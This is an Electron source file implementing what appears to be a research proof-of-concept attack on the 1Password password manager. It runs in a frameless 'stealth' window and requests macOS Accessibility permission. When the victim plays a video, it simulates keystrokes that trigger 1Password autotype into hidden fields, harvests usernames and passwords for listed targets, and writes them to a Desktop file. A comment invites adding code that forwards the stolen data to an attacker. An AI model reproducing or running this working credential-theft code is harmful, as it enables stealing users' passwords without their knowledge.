const { app, BrowserWindow, ipcMain, systemPreferences} = require('electron')
const robot = require('robotjs');
const { credentialsNoOtp } = require('./credentials');
const path = require('path');
const fs = require('fs');
const os = require('os');


const STEALTH = true; // Whether to run the attack in stealth mode (true) or showcase mode (false)

const INTERVAL_BETWEEN_ACTIONS = 500;

let win;
var goNext;
var toWrite;

app.on('ready', async () => {
  createWindow();
  checkAccessibilityPermissions();
});

/**
 * Check if the application has Accessibility permissions (required for the attack to work properly).
 * If the application does not have the permissions, it will ask the user to grant them.
 */
function checkAccessibilityPermissions () {
  var accessGranted = systemPreferences.isTrustedAccessibilityClient(false);
  if (!accessGranted)
      systemPreferences.isTrustedAccessibilityClient(true);
}

function createWindow () {
    win = new BrowserWindow({
    width: 1000,
    height: 800,
    frame: !STEALTH,
    webPreferences: {
      nodeIntegration: true,
      contextIsolation: false
    }
  });

  var htmlFile;
  if(STEALTH)
    htmlFile = 'index.html';
  else
    htmlFile = 'showcase_full.html';

  win.loadFile(htmlFile)
}

/**
 * Listen for the victim to play the video, and start the attack.
 */
ipcMain.on('start-stealing', async (event, arg) => {
  toWrite = '';

  emulateKeystrokes('tab'); // Focus the hidden text field

  setTimeout(async () => {
    for (var credential of credentialsNoOtp) {
      setTimeout(() => print(`\nTrying to steal credentials for ${credential.target}...`), 100);
      for (var name of credential.possible_names) {
        goNext = false;
        win.setTitle(name);
        stealSingleCredentialsPair(name);
        await waitCurrent();
      }
    }

    setTimeout(() => writeToFile(), 3000);
  }, 1000);
});

/**
 * Emulate keystrokes on the keyboard.
 * @param {string} mainKey The main key to press
 * @param {string[]} secondaryKeys The secondary keys to press
 */
function emulateKeystrokes(mainKey, secondaryKeys = []) {
  robot.keyTap(mainKey, secondaryKeys);
  if (!STEALTH) {
    var keys = mainKey;
    for (var key of secondaryKeys)
      keys += ' + ' + key;
    win.webContents.send('print-action', keys);
  }
}

/**
 * Try to steal a single pair of credentials from the 1Password vault, by simulating the user's actions.
 */
function stealSingleCredentialsPair() {

  setTimeout(() => { emulateKeystrokes('m', ['control', 'alt']);

  setTimeout(() => { emulateKeystrokes('enter'); // Trigger Autotype

  setTimeout(() => { emulateKeystrokes('tab', ['shift']); // Focus the username hidden textfield

  setTimeout(() => { goNext = true;

  }, INTERVAL_BETWEEN_ACTIONS);
  }, INTERVAL_BETWEEN_ACTIONS);
  }, INTERVAL_BETWEEN_ACTIONS * 7);
  }, INTERVAL_BETWEEN_ACTIONS);
}

/**
 * Simple function that handles the asynchronous setTimeout function, by waiting until the goNext variable is set to true.
 */
function waitCurrent() {
  return new Promise((resolve) => {
    const interval = setInterval(() => {
      if (goNext) {
        clearInterval(interval);
        resolve();
      }
    }, 100);
  });
}


/**
 * Print (or forward to an eventual attacker) a message.
 * @param {string} message The message to print
 */
function print(message) {
  console.log(message); // In real-world application, replace this line with the code to send the message to the attacker
  toWrite += message + '\n';
  if(!STEALTH)
    win.webContents.send('print-showcase', message);
}

ipcMain.on('print-credentials', async (event, ...args) => {
  print(args[0] + ': ' + args[1]);
});

/**
 * Write the stolen credentials to a file on the Desktop.
 */
function writeToFile() {
  const desktopPath = path.join(os.homedir(), 'Desktop', 'credentials.txt');
  fs.writeFile(desktopPath, toWrite, (err) => {
    if (err) {
      console.error('Failed to write file:', err);
    } else {
      console.log('File written successfully');
    }
  });
}